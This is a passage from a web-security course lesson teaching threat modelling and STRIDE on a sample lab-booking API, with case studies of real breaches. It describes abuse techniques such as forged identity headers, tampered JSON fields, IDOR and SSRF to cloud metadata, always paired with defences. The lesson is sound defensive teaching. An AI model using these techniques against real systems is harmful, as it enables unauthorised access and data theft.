<p class="lead">In <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Start here (1/2)</a> and <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Start here (2/2)</a>, you saw how ordinary mistakes turned into major breaches, and in <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Lesson 0.1</a> you built a safe local lab. Now comes the habit that separates developers who react to bugs after launch from engineers who prevent entire classes of bugs before writing a single route: <strong>threat modelling</strong> — a structured 20-minute design check covering <strong>assets</strong>, <strong>threat actors</strong>, <strong>attack surface</strong>, <strong>trust boundaries</strong>, and <strong>STRIDE</strong>.</p>
<p>Every concept here is taught from scratch, and by the end of this lesson you will not only sketch a threat model for a real booking API (<strong>LabFlow</strong>) — you will turn STRIDE into runnable Node.js code, break all six threat categories locally, patch every single one, and lock them down with automated tests. That prepares you directly for <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3 (Project Milestone 0)</a>, where you will write a 20-minute threat model for your own course-long project.</p>

<h3>What threat modelling is — walking the house blueprint before pouring concrete</h3>
<p>Imagine you are building a house. Before anyone pours concrete, you and the architect walk around the floor plan with a pencil and ask four plain questions: <em>Where will the safe and valuables sit? Who might try to get in — opportunistic burglars, someone testing unlocked windows, or a contractor who still holds an old spare key? How many doors, windows, and vents face the street? And what locks, sensors, or walls do we need on those openings?</em> Moving a door or reinforcing a wall on paper takes twenty minutes and an eraser. Knocking down a finished brick wall after move-in day costs ten times as much.</p>
<p><strong>Threat modelling</strong> is that exact twenty-minute blueprint walk for software. Instead of waiting until a penetration tester, a security scanner, or an attacker finds a flaw in production, you pause right before building a feature (or changing authentication, uploads, payments, or permissions) and systematically ask how someone could abuse your design.</p>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-2-mo-hinh-de-doa-a1.webp" alt="Top-down blueprint illustration of a house encircled by a dashed security boundary, showing glowing doors and windows as entry points probed from outside while an engineer with a flashlight protects an inner vault and database."></p>
<p>Look at the picture above and connect each visual piece to software engineering: the steel vault and database inside are your <strong>assets</strong> (the valuable data and capabilities you must protect); the glowing doors, windows, and side pipe are your <strong>attack surface</strong> (every endpoint, header, upload slot, and webhook an outsider can touch); the red dashed perimeter is the <strong>trust boundary</strong> separating the untrusted outside world from your trusted server internals; and the figures and bots probing from outside are <strong>threat actors</strong>.</p>
<p>This is also why OWASP elevated <strong>A06:2025 Insecure Design</strong> (formerly <strong>A04:2021 Insecure Design</strong>) into the OWASP Top 10. A <em>coding bug</em> (like forgetting a parameterized query) can be patched locally in one line. A <em>design flaw</em> — such as building a password-reset flow, an OAuth account merge, or a presigned upload pipeline without ever verifying who owns the target resource — means the security control was never designed to exist in the first place. Automated code scanners rarely catch missing design controls; a 20-minute threat model catches them while the feature is still cheap to change.</p>

<h4>Adam Shostack's four questions — the backbone of practical threat modelling</h4>
<p>Security author and practitioner <strong>Adam Shostack</strong> (in his landmark 2014 book <em>Threat Modeling: Designing for Security</em>) distilled threat modelling into four simple questions that any developer can run on a whiteboard or a Markdown note — no PhD required:</p>
<ol>
  <li><strong>What are we working on?</strong> Sketch the moving parts (browser, API, database, object storage, third-party APIs), list the <em>assets</em>, mark the <em>attack surface</em>, and draw the <em>trust boundaries</em>.</li>
  <li><strong>What can go wrong?</strong> Walk every boundary crossing with a checklist — most commonly <strong>STRIDE</strong> — to brainstorm realistic abuse scenarios instead of guessing randomly.</li>
  <li><strong>What are we going to do about it?</strong> Pick concrete defenses (mitigations), prioritize by asset impact, and turn them into engineering tasks and automated acceptance tests.</li>
  <li><strong>Did we do a good enough job?</strong> Revisit the model whenever the architecture changes, check whether every mitigation has a green test, and update the model after real bugs or incidents.</li>
</ol>

<p>When you timebox those four questions, a practical developer threat model fits comfortably inside a <strong>20-minute timer</strong> before you open your IDE:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Min 0–5 · Scope</span><span class="lz-t">Sketch flow &amp; list assets</span><span class="lz-d">Draw a 5-box Data Flow Diagram (DFD), name the top assets, list every route/input, and draw the trust boundary line.</span></div>
  <div class="lz-step"><span class="lz-k">Min 5–13 · Brainstorm</span><span class="lz-t">Sweep with STRIDE</span><span class="lz-d">Check each arrow crossing a trust boundary against all six letters: Spoofing, Tampering, Repudiation, Info Disclosure, DoS, Elevation of Privilege.</span></div>
  <div class="lz-step"><span class="lz-k">Min 13–18 · Decide</span><span class="lz-t">Prioritize &amp; pick fixes</span><span class="lz-d">Rank threats by asset sensitivity and likelihood; choose to Mitigate, Eliminate, Transfer, or Accept each one.</span></div>
  <div class="lz-step"><span class="lz-k">Min 18–20 · Lock in</span><span class="lz-t">Write tickets &amp; test criteria</span><span class="lz-d">Convert every top mitigation into a concrete acceptance criterion (for example, "non-owner GET returns 403") backed by a test.</span></div>
</div>

<h3>Assets, threat actors, attack surface, and trust boundaries</h3>
<p>Before you touch STRIDE, you need four crisp building blocks. Without them, threat modelling turns into vague fear ("maybe a hacker hacks our server"). With them, every threat becomes specific and testable.</p>

<h4>1. Assets — what are you actually protecting?</h4>
<p>An <strong>asset</strong> is anything whose loss, alteration, leak, or outage would hurt your users, your team, or your business. Beginners often think "assets = only the <code>users</code> table in PostgreSQL." In reality, a typical Node.js + Next.js + VPS project protects at least five categories of assets:</p>
<table>
  <thead>
    <tr><th>Asset category</th><th>Concrete example in LabFlow / a student web app</th><th>What happens if compromised?</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Credentials &amp; secrets</strong></td><td>Password hashes, JWT/session signing keys, <code>DATABASE_URL</code>, Stripe/VNPay/R2 API keys</td><td>Total account takeover, full database wipe, or runaway cloud bills</td></tr>
    <tr><td><strong>User &amp; business data</strong></td><td>Student emails, booking schedules, private notes, uploaded PDF/video reports</td><td>Privacy violation, leaked personal or thesis data, broken user trust</td></tr>
    <tr><td><strong>State &amp; business integrity</strong></td><td>Booking approval status, wallet balance, order total price, role assignments</td><td>Free bookings, forged approvals, fake payments, or tampered grades</td></tr>
    <tr><td><strong>Compute &amp; financial budget</strong></td><td>VPS CPU/RAM, paid third-party API quotas, R2/S3 storage capacity</td><td>App crashes during demo day or surprise charges on a credit card</td></tr>
    <tr><td><strong>Availability &amp; reputation</strong></td><td>API uptime, domain email reputation, clean hosting bucket without malware</td><td>Service unusable for real users; browser/antivirus flags your domain as unsafe</td></tr>
  </tbody>
</table>

<h4>2. Threat actors — who wants to touch those assets?</h4>
<p>A <strong>threat actor</strong> (attacker) is any person or automated system that could intentionally or accidentally harm your assets. Drop the Hollywood stereotype of a single genius in a dark hoodie targeting you personally — on the real web, you face five distinct actor profiles:</p>
<table>
  <thead>
    <tr><th>Threat actor</th><th>Motivation &amp; skill</th><th>Typical behavior against a web app</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Automated internet bots</strong></td><td>Opportunistic profit (crypto mining, stolen keys, spam); runs 24/7</td><td>Scans every public IPv4 address for <code>/.env</code>, <code>/.git</code>, exposed admin panels, and known CVEs; scrapes public GitHub commits within minutes.</td></tr>
    <tr><td><strong>Curious or dishonest regular users</strong></td><td>Low–medium skill; wants freebies, higher privileges, or someone else's data</td><td>Changes <code>/bookings/101</code> to <code>/bookings/102</code>, tampers with DevTools JSON fields (<code>price: 0</code>, <code>role: "admin"</code>), or abuses coupon/booking limits.</td></tr>
    <tr><td><strong>Credential-stuffing / opportunistic attackers</strong></td><td>Financial gain; reuses breached password lists and public exploit scripts</td><td>Runs automated login lists against <code>/login</code> without rate limits, abuses weak password-reset or OAuth merge logic, or uploads malicious HTML/SVG files.</td></tr>
    <tr><td><strong>Malicious or careless insiders</strong></td><td>Already has repo, VPS, or admin access; error or abuse of trust</td><td>Accidentally commits <code>.env</code>, disables TLS validation to "fix an error", leaves stale admin permissions after leaving a project, or copies user data.</td></tr>
    <tr><td><strong>Targeted / organized attackers</strong></td><td>High skill &amp; persistence; targets high-value financial, enterprise, or supply-chain assets</td><td>Chains multiple bugs (for example SSRF + over-privileged cloud IAM, or a compromised npm/Maven dependency) to pivot deep into infrastructure.</td></tr>
  </tbody>
</table>
<p>Notice a crucial mindset shift: <strong>an already logged-in student account is still a potential threat actor</strong> whenever it tries to act outside its allowed permissions (reading another student's booking or approving its own booking). Authentication tells you <em>who</em> is knocking; it never means you can trust everything they ask for.</p>

<h4>3. Attack surface — every door, window, and vent on your app</h4>
<p>Your <strong>attack surface</strong> is the complete set of points where an untrusted actor can send data into your system or read data out of it. Every new route, query parameter, upload form, or webhook widens your attack surface. When mapping a Node.js + Next.js or Spring Boot web app, do not stop at HTML forms — check all seven surfaces:</p>
<ul>
  <li><strong>HTTP routes &amp; parameters:</strong> REST/GraphQL endpoints, URL path params (<code>:id</code>), query strings, JSON/form request bodies.</li>
  <li><strong>HTTP headers &amp; cookies:</strong> <code>Authorization</code>, <code>Cookie</code>, <code>Origin</code>, <code>Host</code>, <code>X-Forwarded-For</code>, custom headers like <code>X-Internal-Token</code> — <em>every header can be forged by the client</em>.</li>
  <li><strong>File uploads &amp; external URLs:</strong> avatar uploads, presigned R2/S3 upload metadata (<code>Content-Type</code>, object key), "import from URL" or PDF/image generators.</li>
  <li><strong>Real-time &amp; async channels:</strong> WebSocket / Socket.IO events, webhook callbacks (VNPay/MoMo/Stripe), and message queue payloads.</li>
  <li><strong>Client-side bundle &amp; browser storage:</strong> Next.js <code>NEXT_PUBLIC_*</code> variables, JavaScript bundles, <code>localStorage</code>, and DOM sinks.</li>
  <li><strong>Infrastructure &amp; admin interfaces:</strong> Nginx config, open VPS ports (SSH, PostgreSQL 5432, Redis 6379), Docker daemon, CI/CD logs.</li>
  <li><strong>Supply chain:</strong> direct and transitive <code>npm</code> / Maven packages, container base images, and GitHub Actions workflows.</li>
</ul>
<p><strong>Golden rule of attack-surface reduction:</strong> the safest endpoint is the one you delete or never expose. Never leave debug routes (<code>/api/debug</code>, <code>/swagger</code> on prod with write access), unused admin panels, or open database ports exposed to the internet.</p>

<h4>4. Trust boundaries &amp; a mini Data Flow Diagram (DFD)</h4>
<p>A <strong>Data Flow Diagram (DFD)</strong> uses just four simple shapes (or boxes in text) to show how data moves: <strong>External Entities</strong> (users, third-party payment gateways), <strong>Processes</strong> (Next.js frontend, Express/Spring API, background cron worker), <strong>Data Stores</strong> (PostgreSQL, Redis, R2/S3 bucket), and <strong>Data Flows</strong> (arrows carrying HTTP requests, SQL queries, or files).</p>
<p>A <strong>trust boundary</strong> is the invisible line where data crosses from a zone with <em>less</em> trust into a zone with <em>more</em> trust — for example, from a user's browser on the public internet into your Express API, or from a third-party webhook into your backend, or from your API into PostgreSQL. <strong>Every arrow that crosses a trust boundary requires explicit validation, authentication, authorization, or encoding.</strong> Look at the stacked trust boundaries of a real Node.js + Next.js + VPS architecture:</p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Zone 0 · Untrusted</span><span class="lz-v"><strong>Browser, mobile app, curl, internet bots, external webhooks</strong> — attacker controls every byte of URL, headers, cookies, and body.</span></div>
  <div class="lz-layer"><span class="lz-k">Boundary 1 · Edge</span><span class="lz-v"><strong>Nginx / reverse proxy / Cloudflare</strong> — terminates TLS, enforces body-size caps and coarse rate limits, strips spoofed <code>X-Forwarded-For</code> headers. <em>Does NOT know app business rules or record ownership.</em></span></div>
  <div class="lz-layer"><span class="lz-k">Zone 1 · App server</span><span class="lz-v"><strong>Express / Next.js Route Handlers / Spring Boot API</strong> — must verify signed session/JWT, enforce role &amp; record ownership, allowlist body fields, and write audit logs.</span></div>
  <div class="lz-layer"><span class="lz-k">Boundary 2 · Data &amp; egress</span><span class="lz-v"><strong>API → PostgreSQL / Redis / R2 / external URLs</strong> — parameterized queries only (Ch 1), safe presigned upload types &amp; key ownership (Ch 6), SSRF allowlists for outbound fetches (Ch 6).</span></div>
  <div class="lz-layer"><span class="lz-k">Zone 2 · Core assets</span><span class="lz-v"><strong>PostgreSQL, Redis, R2/S3 buckets, runtime env secrets</strong> — bound strictly to private/localhost networks (never exposed on public <code>0.0.0.0</code>), least-privilege DB accounts (Ch 1 &amp; Ch 7).</span></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — "We enabled HTTPS and put Nginx/Cloudflare in front, so any request that reaches our Express or Spring controller is already safe."</strong> HTTPS only encrypts the pipe between the browser and your server so bystanders on coffee-shop Wi-Fi cannot eavesdrop or alter packets in flight. It does <em>not</em> stop the caller themselves from sending forged JSON fields (<code>hours: -5</code>, <code>role: "admin"</code>), tampered headers, SQL injection strings, or another user's booking ID over that encrypted HTTPS pipe. Boundary 1 (TLS/proxy) and Boundary 2 (your application code) solve completely different problems — never drop validation or authorization just because traffic arrived over HTTPS.</p></div>

<h3>STRIDE in plain English: six ways attackers break your design</h3>
<p>When you stare at a DFD and ask "What can go wrong?", blank-page syndrome hits fast. In <strong>1999</strong>, Microsoft engineers <strong>Loren Kohnfelder</strong> and <strong>Praerit Garg</strong> introduced <strong>STRIDE</strong> (later integrated into the Microsoft Security Development Lifecycle and popularized by Adam Shostack) — a six-letter mnemonic that forces you to check every major category of security failure systematically.</p>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-2-mo-hinh-de-doa-a2.webp" alt="Six circular visual badges arranged around a protected web server shield representing the six STRIDE threat categories: a mask, a wrench altering a document, a torn receipt, a magnifying glass peeking at a sealed envelope, a clogged hourglass, and a small key turning into a crown."></p>
<p>Each letter in STRIDE is the direct opposite of a core security property (including the CIA triad from Lesson 0.8: Confidentiality, Integrity, Availability, plus Authentication, Non-repudiation, and Authorization). Here is the complete map connecting each letter to an everyday picture and the exact chapters in this course where you will master its defenses:</p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">S</span><div class="lz-nbody"><div class="lz-ntitle">Spoofing — pretending to be someone (or something) you are not</div><div class="lz-nsub"><strong>Violates: Authentication.</strong> <em>Everyday picture:</em> walking into a university lab wearing a photocopied lecturer badge. <em>On the web:</em> forged cookies/JWTs, stolen passwords, trusting <code>x-user-id</code> headers, OAuth pre-account hijacking, CSRF requests forged from another site. <em>Mastered in:</em> <a href="/courses/web-security/learn?lessonSlug=sec-4-1-mat-khau">Ch 4 (Auth &amp; Sessions)</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Ch 5 (CSRF)</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">T</span><div class="lz-nbody"><div class="lz-ntitle">Tampering — modifying data or code you are not allowed to touch</div><div class="lz-nsub"><strong>Violates: Integrity.</strong> <em>Everyday picture:</em> adding a zero to a paper receipt after the cashier signs it. <em>On the web:</em> SQL/NoSQL/Command injection, mass assignment (injecting <code>status: "approved"</code> or <code>price: 0</code>), altering uploaded file types, tampering with unsigned webhooks. <em>Mastered in:</em> <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Ch 1 (Injection)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">Ch 3 (Mass Assignment)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Ch 6 (Uploads)</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">R</span><div class="lz-nbody"><div class="lz-ntitle">Repudiation — doing an action and later denying you did it (no reliable proof)</div><div class="lz-nsub"><strong>Violates: Non-repudiation / Auditability.</strong> <em>Everyday picture:</em> someone deletes an exam schedule from a shared computer using a shared password, and nobody can prove who did it or when. <em>On the web:</em> missing audit logs on approvals, role changes, deletions, or logins; logs without request/actor IDs or overwritten logs. <em>Mastered in:</em> <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Ch 9 (Security Logging &amp; Monitoring)</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">I</span><div class="lz-nbody"><div class="lz-ntitle">Information Disclosure — exposing secret or private data to unauthorized eyes</div><div class="lz-nsub"><strong>Violates: Confidentiality.</strong> <em>Everyday picture:</em> leaving a student grade sheet face-up on a hallway printer. <em>On the web:</em> IDOR (reading <code>/bookings/102</code> owned by someone else), leaking API keys in Git or <code>NEXT_PUBLIC_*</code>, verbose stack traces in HTTP 500 responses, path traversal, SSRF reading cloud metadata. <em>Mastered in:</em> <a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">Ch 3 (IDOR)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Ch 6 (SSRF)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-7-1-env">Ch 7 (Secrets)</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">D</span><div class="lz-nbody"><div class="lz-ntitle">Denial of Service (DoS) — making the system slow, crashed, or unusable</div><div class="lz-nsub"><strong>Violates: Availability.</strong> <em>Everyday picture:</em> a crowd intentionally blocking a shop doorway so real customers cannot enter. <em>On the web:</em> sending a 500 MB JSON body to crash Node's memory, flooding <code>/login</code> or expensive search endpoints with no rate limit, catastrophic regex backtracking (ReDoS), filling disk/R2 storage with uncleaned uploads. <em>Mastered in:</em> <a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Ch 4 (Rate limits)</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Ch 6 (ReDoS &amp; payload caps)</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">E</span><div class="lz-nbody"><div class="lz-ntitle">Elevation of Privilege — gaining permissions higher than you were granted</div><div class="lz-nsub"><strong>Violates: Authorization.</strong> <em>Everyday picture:</em> a student using a normal classroom key to unlock the principal's vault. <em>On the web:</em> a regular user calling <code>POST /bookings/101/approve</code> or <code>/admin/users</code> because the server only hid the button in React, injecting <code>role: "admin"</code>, XSS stealing an admin session, or RCE escaping into the server OS. <em>Mastered in:</em> <a href="/courses/web-security/learn?lessonSlug=sec-3-2-vai-tro">Ch 3 (RBAC)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Ch 2 (XSS)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">Ch 1 (Command Injection)</a>.</div></div></div>
</div>

<h4>Walking through a real 20-minute threat model on LabFlow</h4>
<p>Suppose your team is about to build three routes for <strong>LabFlow</strong> (our university lab-booking API): <code>POST /api/bookings</code> (student creates a booking), <code>GET /api/bookings/:id</code> (view booking details), and <code>POST /api/bookings/:id/approve</code> (lecturer approves a booking). Here is the exact 6-row STRIDE table your team can produce in 20 minutes on a whiteboard or in <code>docs/threat-model.md</code>:</p>
<table>
  <thead>
    <tr><th>STRIDE</th><th>Concrete threat on LabFlow</th><th>Asset harmed</th><th>Mitigation (engineering control)</th><th>Verification test</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>S</strong> · Spoofing</td><td>Caller forges <code>x-user-id: dr_minh</code> or tampers with an unsigned cookie/token</td><td>Booking approval integrity</td><td>Verify server-signed session/JWT (HMAC/asymmetric) via <code>timingSafeEqual</code>; ignore client identity headers</td><td>Forged token returns <code>401</code></td></tr>
    <tr><td><strong>T</strong> · Tampering</td><td>Student sends <code>{"hours": -5, "status": "approved", "ownerId": "dr_minh"}</code> to <code>POST /api/bookings</code></td><td>Booking records &amp; approval state</td><td>Allowlist accepted fields (<code>room</code>, <code>hours</code>); validate bounds (1–4); derive <code>ownerId</code> from session and force <code>status = "pending"</code></td><td>Negative hours → <code>400</code>; injected <code>status</code> ignored</td></tr>
    <tr><td><strong>R</strong> · Repudiation</td><td>Someone approves or cancels a booking and later claims "I never clicked that"</td><td>Accountability &amp; audit trail</td><td>Write structured audit log (<code>actorId</code>, <code>action</code>, <code>targetId</code>, timestamp) without logging tokens or passwords</td><td>Approve call creates 1 audit entry with real <code>actorId</code></td></tr>
    <tr><td><strong>I</strong> · Info Disclosure</td><td>Student <code>an</code> calls <code>GET /api/bookings/102</code> owned by <code>binh</code> containing private thesis notes</td><td>User &amp; business data</td><td>Enforce ownership or lecturer role check on every read; return generic errors (never stack traces)</td><td>Non-owner read returns <code>403</code></td></tr>
    <tr><td><strong>D</strong> · Denial of Service</td><td>Bot sends a multi-megabyte JSON payload or floods booking endpoints in a tight loop</td><td>API uptime &amp; VPS budget</td><td>Enforce strict body-size cap (<code>413</code>) and per-IP/user rate limits (<code>429</code>)</td><td>Oversized body → <code>413</code>; burst over cap → <code>429</code></td></tr>
    <tr><td><strong>E</strong> · Elevation of Privilege</td><td>Logged-in student sends <code>x-user-role: lecturer</code> to <code>POST /api/bookings/101/approve</code></td><td>Approval state</td><td>Read role strictly from verified server session/DB, never from request headers or body</td><td>Student calling approve returns <code>403</code></td></tr>
  </tbody>
</table>

<h4>Prioritizing threats in 3 minutes (Impact × Likelihood)</h4>
<p>In a real feature, STRIDE easily yields 10–15 rows — too many to fix all at once on a tight sprint. Instead of arguing over numeric scores, rate each row <strong>High / Medium / Low</strong> on <strong>Impact</strong> (how sensitive the asset is) and <strong>Likelihood</strong> (how easy it is to exploit). Here is a quick 3-row prioritization example on LabFlow:</p>
<table>
  <thead>
    <tr><th>LabFlow STRIDE threat</th><th>Impact</th><th>Likelihood</th><th>Priority &amp; why we tackle it in this order</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>[E] Elevation of Privilege:</strong> student spoofs <code>x-user-role: lecturer</code> on <code>POST /api/bookings/:id/approve</code></td><td><strong>High</strong></td><td><strong>High</strong></td><td><strong>P0 · Fix first:</strong> any logged-in student can forge one header in seconds and hijack lab approvals; a 5-line server-side role check delivers the biggest risk drop immediately.</td></tr>
    <tr><td><strong>[D] Denial of Service:</strong> no body-size cap or rate limit on <code>/api/bookings</code></td><td><strong>Medium</strong></td><td><strong>Medium</strong></td><td><strong>P1 · Fix before launch:</strong> no private data is leaked, yet a buggy client loop or spam script can freeze the VPS on demo day; adding a body cap (<code>413</code>) and per-actor rate limit (<code>429</code>) is a fast middleware win.</td></tr>
    <tr><td><strong>[R] Repudiation:</strong> no immutable external log shipping (SIEM) yet — only local structured logs on <code>approve</code></td><td><strong>Low</strong></td><td><strong>Low</strong></td><td><strong>P2 · Schedule later:</strong> structured server audit logs on sensitive actions cover a small campus MVP today; tamper-evident external log archiving can wait until the app handles exams or payments.</td></tr>
  </tbody>
</table>
<p><strong>Rule of thumb:</strong> fix every <strong>High × High</strong> and <strong>High × Medium</strong> row first (that naturally selects your top 3–6 threats), bundle cheap <strong>Medium × Medium</strong> controls into the same sprint, and record <strong>Low × Low</strong> items as follow-up tickets or explicitly accepted risks.</p>

<h4>Four ways to respond to a threat (Step 3 of Shostack)</h4>
<p>Not every threat gets fixed the same way. Once a threat lands in your table, engineering teams pick one of four deliberate responses (known in risk management as the <strong>META</strong> options):</p>
<ul>
  <li><strong>Mitigate (reduce):</strong> add a security control so the attack fails or hurts far less — for example, parameterized queries, ownership checks, rate limits, or HMAC verification. This is the most common action for developers.</li>
  <li><strong>Eliminate (remove):</strong> delete the risky feature or shrink the attack surface entirely — for example, dropping an unnecessary "fetch arbitrary URL" feature removes SSRF at zero maintenance cost.</li>
  <li><strong>Transfer (shift):</strong> hand the high-risk heavy lifting to a specialized, audited provider — for example, using Stripe/VNPay hosted checkout instead of storing raw credit-card numbers on your VPS (note: you transfer card-storage risk, <em>not</em> responsibility for verifying webhooks!).</li>
  <li><strong>Accept (document):</strong> for very low-impact, low-likelihood risks where the fix costs far more than the potential damage, explicitly write down <em>why</em> the team accepts it and who signed off — never "silently ignore" a high-severity threat.</li>
</ul>

<h4>Advanced nuances interviewers love to ask about</h4>
<p>Once you grasp basic STRIDE, two deeper ideas immediately set you apart in internships and interviews:</p>
<ul>
  <li><strong>STRIDE-per-Element vs. STRIDE-per-Interaction:</strong> In a basic review (<em>STRIDE-per-Element</em>), you check each box on the DFD individually (for example, Data Stores mainly care about T, R, I, D). In a deeper review (<em>STRIDE-per-Interaction</em>), you examine how <em>two features or arrows interact across a boundary</em> — such as "OAuth login meets an unverified email/password account" or "presigned upload meets an automatic cleanup cron job". Many nasty real-world bugs live in the <em>interaction</em>, not inside a single isolated function.</li>
  <li><strong>Companion frameworks beyond STRIDE:</strong> You do not need to memorize them now, just know when teams mention their names: <strong>Attack Trees</strong> (a tree diagram showing multi-step chains an attacker combines to reach one goal, like stealing an admin session), <strong>LINDDUN</strong> (a STRIDE-like mnemonic specifically for <em>privacy</em> threats such as linkability and data disclosure — useful alongside <a href="/courses/privacy-data-law">Privacy &amp; Data Protection Law</a>), <strong>PASTA</strong> (a 7-stage risk-centric process used by larger security teams), and <strong>DREAD</strong> (an older Microsoft numeric scoring system that Microsoft itself later stopped recommending because people argued endlessly over whether a bug scored "7" or "8" instead of fixing it).</li>
</ul>

<h3>The attacker's angle: real breaches and student bugs a 20-minute threat model catches</h3>
<p>Threat modelling is not academic paperwork. Look at three documented real-world incidents through the exact lens of <strong>Assets, Attack Surface, Trust Boundaries, and STRIDE</strong>:</p>
<ul>
  <li><strong>Facebook "View As" token leak (September 2018 — documented by Facebook Newsroom / Engineering disclosures on 28 Sep and 12 Oct 2018):</strong> This is the textbook case of <strong>A06:2025 Insecure Design</strong> and <strong>STRIDE-per-Interaction</strong>. Three separate features — <em>View As</em> (previewing your own profile as someone else sees it), a <em>Happy Birthday</em> video uploader introduced in July 2017, and an update to that video uploader in September 2018 — collided across an unexpected interaction. When someone used <em>View As</em> on a post where the video uploader should never have appeared, the uploader generated a valid access token belonging to the <em>viewed user</em> (<strong>S — Spoofing</strong> + <strong>I — Information Disclosure</strong>). Facebook initially warned nearly 50 million accounts might be affected and, after investigation (12 October 2018), confirmed attackers stole access tokens for roughly <strong>30 million</strong> accounts (accessing profile data on about 29 million). <em>Defense:</em> re-run a quick 20-minute threat model whenever a new change interacts with existing authentication or "impersonation/preview" features, and enforce token-issuance invariants at the token service itself.</li>
  <li><strong>Capital One (2019 — documented by Capital One and U.S. DOJ disclosures):</strong> Looking back at the incident from Lesson 0.8 with your new DFD eyes, the hidden killer was an <strong>unmapped outbound trust boundary</strong>. A misconfigured Web Application Firewall (WAF) allowed <strong>SSRF</strong> (Server-Side Request Forgery) requests from the internet to reach the internal AWS EC2 Instance Metadata Service at <code>169.254.169.254</code> and retrieve temporary IAM credentials (<strong>I — Information Disclosure</strong> + <strong>E — Elevation of Privilege</strong>). <em>Defense:</em> draw outbound server fetches on your DFD as a trust boundary, enforce AWS IMDSv2 (session-oriented metadata), and grant EC2 roles least privilege (Chapter 6).</li>
  <li><strong>MOVEit Transfer (2023 — CVE-2023-34362, documented by NVD &amp; CISA):</strong> A managed file-transfer web app sits directly on top of ultra-high-value assets (confidential enterprise files) while exposing a public internet attack surface. A single SQL injection flaw (<strong>T — Tampering</strong> + <strong>I — Information Disclosure</strong> + <strong>E — Elevation of Privilege</strong>) let attackers compromise sensitive files across thousands of organizations (according to public advisories and incident reports). <em>Defense:</em> protect high-sensitivity assets with strict parameterized queries (Chapter 1), minimal public exposure, and rapid patching (Chapter 8).</li>
</ul>

<div class="note-ct"><strong>Re-examining three real bugs from a live student production project through STRIDE:</strong>
<p>Remember the real internal bug log from a student production web system we saw in Lessons 0.8 and 0.9 (anonymised, reported at their exact recorded severity). Notice how a 20-minute DFD + STRIDE walk <em>before coding</em> would have flagged every single one of them:</p>
<ul>
  <li><strong>Presigned R2 file upload (14/11/2026 — reproduced in a lab, no recorded exploitation in production):</strong> Two upload endpoints signed whatever <code>Content-Type</code> the client declared (allowing active HTML/SVG/JS uploads into the shared media bucket), and the <code>/files/upload/presign-r2/complete</code> endpoint accepted any object key matching a video regex without verifying ownership — letting a caller enqueue someone else's object for cleanup deletion. <em>STRIDE catch:</em> drawing the trust boundary around presign and <code>complete</code> immediately raises <strong>[T] Tampering</strong> (untrusted <code>Content-Type</code>), <strong>[E] Elevation of Privilege</strong> (acting on another user's object key), and <strong>[D] Denial of Service</strong> (orphaned oversized objects left behind).</li>
  <li><strong>Password change &amp; <code>roleVersion</code> check (15/11/2026):</strong> Changing a password or role incremented <code>roleVersion</code> in the database, but REST middleware and <code>/auth/refresh</code> never compared the token's <code>roleVersion</code> against the database — letting old or leaked tokens stay valid and refreshable for up to 30 days. <em>STRIDE catch:</em> asking <strong>[S] Spoofing / [E] Elevation of Privilege</strong> on the token-validation arrow ("what if this user's password or role changed five minutes ago?") exposes the missing revocation check immediately.</li>
  <li><strong>OAuth account merge into an unverified account (15/11/2026 — caught during code review, no recorded exploitation in production):</strong> Merging Google/Facebook/Apple login into an unverified email/password account marked <code>emailVerified: true</code> while leaving the pre-registered password active. <em>STRIDE catch:</em> a <em>STRIDE-per-Interaction</em> check on "OAuth login meets local registration" immediately flags <strong>[S] Spoofing</strong> (pre-account hijacking) and demands clearing <code>password: null</code> on merge into an unverified account.</li>
</ul>
</div>

<p>Play <strong>"what if?"</strong> on your upcoming SWP391 project or OJT sprint right now:</p>
<ul>
  <li><strong>What if</strong> your team adds a VNPay or MoMo payment webhook endpoint (<code>POST /api/payments/webhook</code>) and forgets to draw the trust boundary from the internet to that route? Anyone on the internet could send a fake <code>status: "PAID"</code> JSON body (<strong>[S] Spoofing</strong> + <strong>[T] Tampering</strong>) unless you verify the cryptographic HMAC signature and re-check the order amount on the server (see <a href="/courses/online-payments">Online Payments</a>).</li>
  <li><strong>What if</strong> you build an "Export invoice to PDF" button that sends raw HTML from the browser to a headless Chrome/Puppeteer service on your server? Walking the DFD flags <strong>[I] Information Disclosure</strong> and <strong>[E] Elevation of Privilege</strong> (SSRF / local file read via injected HTML tags) — the clean design sends only an <code>invoiceId</code> and renders the HTML strictly on the server.</li>
  <li><strong>What if</strong> you add an "Import avatar from image URL" feature without drawing an outbound arrow from your server? A quick STRIDE check catches <strong>[I] Information Disclosure</strong> (SSRF to internal Redis/metadata) and <strong>[D] Denial of Service</strong> (pointing your server at a 10 GB video stream).</li>
</ul>

<h4>What FEELS like threat modelling (NOT enough) vs. what actually works</h4>
<table>
  <thead>
